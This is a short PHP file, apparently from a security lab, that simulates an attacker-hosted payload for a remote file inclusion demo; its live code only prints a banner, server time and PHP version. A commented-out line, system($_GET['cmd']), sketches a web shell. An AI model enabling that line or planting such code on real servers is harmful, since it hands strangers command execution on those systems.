<?php
/**
 * Simulated attacker payload (normally hosted on attacker's server).
 * When included via RFI, this code runs on the vulnerable server.
 */
echo "<h1>RFI Payload Executed!</h1>";
echo "<p>If you see this, the server included a remote/local file and ran its PHP code.</p>";
echo "<p>Server time: " . date('Y-m-d H:i:s') . "</p>";
echo "<p>PHP version: " . PHP_VERSION . "</p>";
// In a real attack, attacker might run system commands, steal data, etc.
// system($_GET['cmd']);  // example - commented out for safety
?>
